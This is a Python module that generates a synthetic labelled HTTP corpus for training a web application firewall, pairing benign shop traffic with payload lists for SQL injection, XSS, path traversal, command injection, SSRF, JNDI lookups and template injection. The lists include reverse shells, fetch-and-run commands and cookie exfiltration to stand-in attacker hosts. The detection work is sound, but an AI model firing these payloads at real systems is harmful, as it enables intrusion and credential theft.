"""Synthetic labelled HTTP request corpus used to bootstrap the model.

This is *generated* data: grammars for benign traffic and for seven attack families, with realistic
placement (query, path, JSON/form body, cookie, user-agent) and evasions (URL/double encoding, case
mixing, SQL comments, whitespace tricks). It is a starting point only - the learning loop then
adds analyst-verified labels from real traffic seen by the WAF.
"""

import json
import random
from urllib.parse import quote

# ---------------------------------------------------------------------------- benign vocabulary
WORDS = ("shoes jacket winter boots running trail hiking tent backpack lamp desk chair coffee mug gift card "
         "red blue green black large small cotton wool leather waterproof sale new arrivals kids women men "
         "garden kitchen knife set bluetooth speaker headphones charger cable usb-c laptop stand monitor "
         "notebook pen paper travel bag camera lens tripod yoga mat water bottle sunglasses watch").split()
PHRASES = ["o'reilly books", "rock & roll t-shirt", "c++ primer", "select a plan", "drop shipping",
           "union jack flag", "1/2 inch pipe", "100% cotton", "rose & thorn", "kids' shoes", "men's jacket",
           "what is <3", "a+b testing", "where's my order?", "50% off", "script writing course", "alert bracelet",
           "order by date", "from scratch baking", "insert coin bank", "table lamp", "update firmware",
           "delete account", "and/or", "if-then-else", "\"quoted search\"", "price < 100", "size > 10",
           "café crème", "naïve art", "東京 travel guide", "São Paulo", "naïve bayes", "1=1 math puzzle",
           "path/to/file explained", "ls vs dir", "cat toys", "ping pong table", "echo dot", "curl iron",
           "java tutorial", "python list comprehension", "{curly braces} meaning", "$5 coupon", "#hashtag ideas",
           "user@example.com", "semi;colon", "1+1", "x-small", "back-to-school", "e.g. examples"]
FIRST = ["anna", "omar", "li", "sofia", "james", "fatima", "lukas", "mei", "noah", "aisha", "pierre", "zoë"]
LAST = ["o'brien", "smith", "d'angelo", "nguyen", "müller", "khan", "garcía", "van der berg", "lee"]
SLUGS = ["summer-sale", "how-to-choose-boots", "release-notes-4-2", "privacy-policy", "about-us", "careers",
         "shipping-and-returns", "size-guide", "blog/2026/11/winter-gear", "help/payment-methods"]
UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148",
    "Mozilla/5.0 (Linux; Android 15; Pixel 9) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Mobile Safari/537.36",
    "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
    "Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)",
    "curl/8.10.1", "python-requests/2.32.3", "okhttp/4.12.0", "PostmanRuntime/7.42.0",
]
ATTACK_UAS = UAS[:5] + ["sqlmap/1.8.11#stable (https://sqlmap.org)", "Mozilla/5.0 (compatible; Nmap Scripting Engine)",
                        "Nikto/2.5.0", "python-requests/2.32.3", "curl/8.10.1", "Go-http-client/1.1"]


def _word(r):
    return r.choice(WORDS)


TECH = ("admin select union order by from where insert update delete drop table script alert prompt confirm "
        "exec system file path root user password login shell command ping echo cat ls dir java php python "
        "template config include import load sleep wait delay null true false version information schema").split()


def _text(r):
    n = r.randint(1, 4)
    c = r.random()
    if c < 0.3:
        return r.choice(PHRASES)
    if c < 0.5:
        # Ordinary searches that happen to contain words attackers also use.
        words = [_word(r) for _ in range(n)]
        words.insert(r.randint(0, len(words)), r.choice(TECH))
        return " ".join(words)
    if c < 0.58:
        return f"{r.choice(FIRST)} {r.choice(LAST)}"
    return " ".join(_word(r) for _ in range(n))


def _sentence(r):
    parts = [r.choice(["Hi,", "Hello", "Thanks!", "Question:", "Hey team,", ""]),
             r.choice(["my order hasn't arrived", "can I return the boots I bought?", "the size guide says 42 but",
                       "I'd like to change my address to 12 O'Connell St.", "please cancel order #4821",
                       "is the jacket waterproof (really)?", "your site shows <no stock> for the lamp",
                       "I tried to select the blue one and it failed", "can you update my email; it's wrong",
                       "the coupon 'WINTER25' doesn't work", "love the product - 5/5 :)", "price was $49.99 & now $59",
                       "how do I use SELECT * FROM in Excel? lol", "my username is admin_jane", "the path C:\\Users\\me is fine"]),
             r.choice(["", "Regards, " + r.choice(FIRST).title(), "Cheers", "Thank you in advance."])]
    return " ".join(p for p in parts if p)


def _q(params):
    return "&".join(f"{quote(str(k), safe='')}={quote(str(v), safe='')}" for k, v in params)


def _hdr(r, ua=None, cookie=True):
    h = {"user-agent": ua or r.choice(UAS), "accept": "text/html,application/json"}
    if cookie and r.random() < 0.6:
        h["cookie"] = f"session={r.getrandbits(64):016x}; lang={r.choice(['en', 'de', 'fr', 'ur'])}; consent=yes"
    if r.random() < 0.4:
        h["referer"] = f"https://shop.example/{r.choice(['', 'products', 'search?q=boots', 'cart'])}"
    return h


def benign(r):
    """One benign request: (method, uri, headers, body)."""
    kind = r.random()
    h = _hdr(r)
    pid = r.randint(1, 99999)
    if kind < 0.18:
        return "GET", "/search?" + _q([("q", _text(r))] + ([("page", r.randint(1, 30))] if r.random() < .4 else [])
                                      + ([("sort", r.choice(["price_asc", "price_desc", "newest", "rating"]))] if r.random() < .4 else [])), h, ""
    if kind < 0.30:
        return "GET", r.choice([f"/products/{pid}", f"/product?id={pid}", f"/p/{_word(r)}-{pid}", f"/category/{_word(r)}?page={r.randint(1, 9)}"]), h, ""
    if kind < 0.40:
        return "GET", r.choice(["/static/js/app.%x.js" % r.getrandbits(32), "/static/css/main.%x.css" % r.getrandbits(32),
                                f"/images/{_word(r)}-{pid}.jpg", "/favicon.ico", "/robots.txt", "/sitemap.xml", "/fonts/inter.woff2"]), h, ""
    if kind < 0.48:
        return "GET", "/" + r.choice(SLUGS + ["", "cart", "checkout", "account", "account/orders", "wishlist", "contact"]) + \
            (("?" + _q([("utm_source", r.choice(["newsletter", "google", "facebook"])), ("utm_campaign", r.choice(SLUGS))])) if r.random() < .25 else ""), h, ""
    if kind < 0.58:
        h["content-type"] = "application/json"
        body = json.dumps(r.choice([
            {"productId": pid, "qty": r.randint(1, 5), "size": r.choice(["S", "M", "L", "42"])},
            {"name": f"{r.choice(FIRST).title()} {r.choice(LAST).title()}", "email": f"{r.choice(FIRST)}@example.com", "newsletter": True},
            {"query": _text(r), "filters": {"color": r.choice(["red", "blue"]), "price": {"lt": r.randint(20, 300)}}},
            {"rating": r.randint(1, 5), "review": _sentence(r)},
            {"address": {"line1": f"{r.randint(1, 200)} {r.choice(['High St', 'Main Rd', 'Rue de la Paix'])}", "city": r.choice(["Lahore", "Berlin", "Austin"]), "zip": f"{r.randint(10000, 99999)}"}},
        ]))
        return r.choice(["POST", "PUT"]), r.choice(["/api/cart", "/api/v1/users/me", "/api/v2/orders", "/api/reviews", "/api/search"]), h, body
    if kind < 0.68:
        h["content-type"] = "application/x-www-form-urlencoded"
        body = r.choice([
            _q([("name", f"{r.choice(FIRST)} {r.choice(LAST)}"), ("email", f"{r.choice(FIRST)}@example.com"), ("message", _sentence(r))]),
            _q([("username", r.choice([r.choice(FIRST) + str(r.randint(1, 99)), r.choice(LAST), f"{r.choice(FIRST)}.{r.choice(LAST)}",
                                       r.choice(["admin", "administrator", "root_user", "admin_jane", "sales-admin", "support"]),
                                       f"{r.choice(FIRST)}@example.com"])),
                ("password", r.choice(["%x" % r.getrandbits(40), "Winter!2026", "p@ss'word#1", "correct horse battery", "S3cure&Long-pass"])),
                ("remember", "on")]),
            _q([("comment", _sentence(r)), ("post_id", pid)]),
            _q([("coupon", r.choice(["WINTER25", "FREESHIP", "VIP-10"])), ("cart", pid)]),
        ])
        return "POST", r.choice(["/contact", "/login", "/comments", "/cart/apply-coupon", "/account/profile"]), h, body
    if kind < 0.78:
        res = r.choice(['users', 'orders', 'products', 'inventory', 'admin/reports', 'customers', 'items'])
        if r.random() < .5:
            return "GET", f"/api/{r.choice(['v1/', 'v2/', ''])}{res}/{pid}" + \
                (("?" + _q([("fields", "id,name,price"), ("include", r.choice(["reviews", "variants"]))])) if r.random() < .5 else ""), h, ""
        page = r.sample([("limit", r.choice([10, 20, 50, 100])), ("offset", r.randint(0, 500)), ("page", r.randint(1, 40)),
                         ("per_page", r.choice([12, 24, 48])), ("cursor", "%x" % r.getrandbits(48)), ("order", r.choice(["asc", "desc"])),
                         ("sort_by", r.choice(["created_at", "price", "name", "id"])), ("select", r.choice(["id,name", "all", "summary"])),
                         ("status", r.choice(["active", "shipped", "pending"])), ("q", _text(r))], r.randint(1, 4))
        return "GET", f"/api/{r.choice(['v1/', 'v2/', ''])}{res}?{_q(page)}", h, ""
    if kind < 0.84:
        return "GET", "/redirect?" + _q([("url", r.choice(["/account", "/cart", "https://shop.example/checkout", "/products?page=2"]))]), h, ""
    if kind < 0.90:
        return "GET", "/" + "?" + _q([("lang", r.choice(["en-US", "de-DE", "ur-PK"])), ("currency", r.choice(["USD", "EUR", "PKR"])),
                                       ("date", f"2026-{r.randint(1, 12):02d}-{r.randint(1, 28):02d}"), ("tz", "Europe/Berlin")]), h, ""
    if kind < 0.95:
        h["content-type"] = "application/json"
        return "POST", "/graphql", h, json.dumps({"query": "query($id: ID!) { product(id: $id) { id name price reviews(first: 5) { rating } } }", "variables": {"id": str(pid)}})
    return "GET", "/help/search?" + _q([("q", r.choice(PHRASES))]), h, ""


# ---------------------------------------------------------------------------- attack grammars
SQLI = [
    "' or 1=1--", "' or '1'='1", "\" or \"\"=\"", "1 or 1=1", "admin'--", "' or 1=1#", "') or ('1'='1",
    "1' and 1=2 union select {cols}--", "-1 union all select {cols}--", "' union select username,password from users--",
    "1; drop table users--", "'; exec xp_cmdshell('dir')--", "1' and sleep({n})--", "1 and benchmark(5000000,md5(1))",
    "'; waitfor delay '0:0:{n}'--", "1' and (select pg_sleep({n}))--", "1 order by {n}--", "' group by password having 1=1--",
    "' and extractvalue(1,concat(0x7e,version()))--", "' and updatexml(1,concat(0x7e,database()),1)--",
    "1 and 1=convert(int,@@version)", "' and substring(@@version,1,1)='5", "1' and ascii(substr((select user()),1,1))>64--",
    "' union select null,table_name from information_schema.tables--", "1 and (select count(*) from sysobjects)>0",
    "' or exists(select * from users where username='admin')--", "1';select load_file('/etc/passwd')--",
    "' into outfile '/var/www/shell.php'--", "' or 'x'='x", "1' or sleep({n}) or '", "1)) or ((1=1",
    "' and 1=(select 1 from dual where 1=1)--", "' || (select version()) || '", "1 rlike (select 1)",
    "' or true--", "-1' or 2>1--", "id=1;shutdown--", "' having 1=1--", "char(115,101,108,101,99,116)",
]
XSS = [
    "<script>alert({n})</script>", "<script>alert(document.cookie)</script>", "\"><script>alert({n})</script>",
    "<img src=x onerror=alert({n})>", "<svg/onload=alert({n})>", "<svg onload=confirm`{n}`>", "javascript:alert(document.domain)",
    "<iframe src=javascript:alert({n})>", "<body onload=alert({n})>", "'-alert({n})-'", "\";alert({n});//",
    "<details open ontoggle=alert({n})>", "<a href=\"javascript:alert({n})\">x</a>", "<input autofocus onfocus=alert({n})>",
    "<script src=//evil.example/x.js></script>", "<img src=1 onerror=fetch('//evil.example/?c='+document.cookie)>",
    "<scr<script>ipt>alert({n})</scr</script>ipt>", "<math><mtext><img src=x onerror=alert({n})>", "<video><source onerror=alert({n})>",
    "<object data=javascript:alert({n})>", "<embed src=javascript:alert({n})>", "<marquee onstart=alert({n})>",
    "<div style=\"background:url(javascript:alert({n}))\">", "{{constructor.constructor('alert({n})')()}}",
    "<svg><animate onbegin=alert({n}) attributeName=x>", "<x onclick=alert({n})>click", "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
    "<img src=x:x onerror=eval(atob('YWxlcnQoMSk='))>", "\"><img src=x onerror=prompt({n})>", "</textarea><script>alert({n})</script>",
    "<style>@import'//evil.example/x.css';</style>", "<base href=//evil.example/>", "<form action=javascript:alert({n})><button>x",
]
TRAVERSAL = [
    "../../../../etc/passwd", "..%2f..%2f..%2fetc%2fpasswd", "....//....//....//etc/passwd", "..\\..\\..\\windows\\win.ini",
    "/etc/shadow", "../../../../../../proc/self/environ", "php://filter/convert.base64-encode/resource=index.php",
    "file:///etc/passwd", "..%252f..%252f..%252fetc%252fpasswd", "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/hosts",
    "../../../../etc/passwd%00.jpg", "/var/www/../../etc/group", "..;/..;/..;/etc/passwd", "../../boot.ini",
    "../../../../../windows/system32/drivers/etc/hosts", "php://input", "expect://id", "zip://shell.jpg#payload.php",
    "/proc/self/cmdline", "../../../../root/.ssh/id_rsa", "....\\\\....\\\\....\\\\windows\\\\win.ini", "../WEB-INF/web.xml",
    "/.git/config", "../../.env", "..%c0%af..%c0%afetc/passwd", "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+",
]
CMDI = [
    "; cat /etc/passwd", "| id", "&& whoami", "`id`", "$(id)", "; ls -la /", "| nc -e /bin/sh 203.0.113.7 4444",
    "; wget http://203.0.113.7/x.sh -O /tmp/x; sh /tmp/x", "$(curl -s http://203.0.113.7/s|sh)", "; ping -c {n} 127.0.0.1",
    "|| sleep {n}", "%0aid", "; uname -a", "& type C:\\windows\\win.ini", "| powershell -nop -enc SQBFAFgA",
    "; bash -i >& /dev/tcp/203.0.113.7/4444 0>&1", "; rm -rf /tmp/*", "`sleep {n}`", "$(sleep {n})", "; echo cHduZWQ= | base64 -d",
    "| cmd /c dir", "; python -c 'import os;os.system(\"id\")'", "& net user", "; chmod +x /tmp/x", "${IFS}cat${IFS}/etc/passwd",
    "; perl -e 'print 1'", "| busybox telnetd -l /bin/sh", "a;id;", "1|whoami", "; curl http://203.0.113.7/$(whoami)",
]
SSRF = [
    "http://169.254.169.254/latest/meta-data/", "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "http://metadata.google.internal/computeMetadata/v1/", "http://127.0.0.1:{port}/admin", "http://localhost:{port}/",
    "http://[::1]:{port}/", "http://0x7f000001/", "http://2130706433/", "http://0.0.0.0:{port}/", "gopher://127.0.0.1:6379/_FLUSHALL",
    "dict://127.0.0.1:11211/stats", "file:///etc/passwd", "http://10.0.0.1/internal", "http://192.168.0.1/cgi-bin/",
    "http://127.1:{port}/", "http://localtest.me/", "http://169.254.169.254.nip.io/", "ftp://127.0.0.1/", "http://[0:0:0:0:0:ffff:127.0.0.1]/",
    "http://100.100.100.200/latest/meta-data/", "http://instance-data/latest/", "ldap://127.0.0.1:389/",
]
JNDI = [
    "${jndi:ldap://203.0.113.7:1389/a}", "${jndi:rmi://203.0.113.7/x}", "${jndi:dns://203.0.113.7/a}",
    "${${lower:j}ndi:${lower:l}dap://203.0.113.7/a}", "${${::-j}${::-n}${::-d}${::-i}:ldap://203.0.113.7/a}",
    "${jndi:ldaps://evil.example/a}", "${${env:NaN:-j}ndi${env:NaN:-:}ldap://evil.example/a}", "${jndi:${lower:l}${lower:d}a${lower:p}://x.example/}",
    "${${upper:j}ndi:ldap://evil.example/}", "${jndi:iiop://evil.example/a}", "${jndi:nis://evil.example/}",
    "${ctx:loginId}${jndi:ldap://evil.example/a}", "%24%7Bjndi%3Aldap%3A%2F%2Fevil.example%2Fa%7D", "${jndi:http://evil.example/a}",
]
SSTI = [
    "{{7*7}}", "${7*7}", "{{config.items()}}", "{{''.__class__.__mro__[1].__subclasses__()}}", "<%= 7*7 %>", "#{7*7}",
    "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}", "{{self.__init__.__globals__}}",
    "{% for x in ().__class__.__base__.__subclasses__() %}{{x}}{% endfor %}", "${T(java.lang.Runtime).getRuntime().exec('id')}",
    "{{lipsum.__globals__.os.popen('id').read()}}", "*{7*7}", "{{cycler.__init__.__globals__.os.popen('id').read()}}",
    "<#assign ex=\"freemarker.template.utility.Execute\"?new()>${ex(\"id\")}", "{{range.constructor(\"return global.process\")()}}",
    "@(1+2)", "{{4*4}}[[5*5]]", "{php}echo `id`;{/php}", "{{_self.env.registerUndefinedFilterCallback('exec')}}",
]
FAMILIES = {"sqli": SQLI, "xss": XSS, "traversal": TRAVERSAL, "cmdi": CMDI, "ssrf": SSRF, "jndi": JNDI, "ssti": SSTI}

PARAMS = {
    "sqli": ["id", "user", "username", "q", "search", "category", "order", "sort", "pid", "item"],
    "xss": ["q", "search", "name", "comment", "message", "redirect", "title", "callback", "ref"],
    "traversal": ["file", "path", "page", "template", "doc", "download", "include", "img", "lang"],
    "cmdi": ["host", "ip", "cmd", "exec", "domain", "ping", "query", "filename", "target"],
    "ssrf": ["url", "uri", "dest", "redirect", "image_url", "callback", "feed", "webhook", "next", "proxy"],
    "jndi": ["q", "user", "name", "x-api-version", "search", "token"],
    "ssti": ["name", "template", "q", "message", "subject", "greeting", "title"],
}


def _evade(r, s, family):
    """Apply a random evasion technique."""
    c = r.random()
    if family == "sqli" and c < 0.2:
        s = s.replace(" ", r.choice(["/**/", "+", "%09", "%0a"]))
    elif c < 0.35:
        s = "".join(ch.upper() if r.random() < .5 else ch for ch in s)
    elif c < 0.5:
        return quote(s, safe=""), True  # already URL-encoded (will be double-encoded on the wire)
    return s, False


def attack(r, family):
    tpl = r.choice(FAMILIES[family])
    payload = (tpl.replace("{n}", str(r.randint(1, 9))).replace("{cols}", ",".join(["null"] * r.randint(1, 6)))
               .replace("{port}", str(r.choice([22, 80, 2375, 6379, 8080, 9200]))))
    payload, enc = _evade(r, payload, family)
    prefix = r.choice(["", "", str(r.randint(1, 999)), _word(r)]) if family in ("sqli", "cmdi") else ""
    value = prefix + payload
    h = _hdr(r, ua=r.choice(ATTACK_UAS))
    place = r.random()
    param = r.choice(PARAMS[family])
    if family == "jndi" and place < 0.4:
        h[r.choice(["user-agent", "referer"])] = value if not enc else payload
        return "GET", r.choice(["/", "/login", "/api/v1/products", "/search?q=" + quote(_text(r))]), h, ""
    if place < 0.55:
        extra = [(r.choice(["page", "lang", "sort"]), r.choice(["1", "en", "newest"]))] if r.random() < .4 else []
        qs = "&".join([f"{param}={value if enc else quote(value, safe='')}"] + [f"{k}={v}" for k, v in extra])
        path = r.choice(["/search", "/product", "/api/v1/items", "/index.php", "/view", "/download", "/fetch", "/preview", "/"])
        return "GET", f"{path}?{qs}", h, ""
    if place < 0.7 and family in ("traversal",):
        return "GET", "/static/" + value.lstrip("/"), h, ""
    if place < 0.85:
        h["content-type"] = "application/json"
        return "POST", r.choice(["/api/v1/search", "/api/orders", "/api/profile", "/api/import", "/graphql"]), h, json.dumps({param: value, "page": 1})
    h["content-type"] = "application/x-www-form-urlencoded"
    return "POST", r.choice(["/login", "/contact", "/comments", "/admin/tools", "/upload"]), h, f"{param}={value if enc else quote(value, safe='')}&submit=1"


def generate(n_benign=9000, n_per_attack=1300, seed=1):
    """Yield (method, uri, headers, body, label) tuples."""
    r = random.Random(seed)
    out = [(*benign(r), "benign") for _ in range(n_benign)]
    for fam in FAMILIES:
        out += [(*attack(r, fam), fam) for _ in range(n_per_attack)]
    r.shuffle(out)
    return out
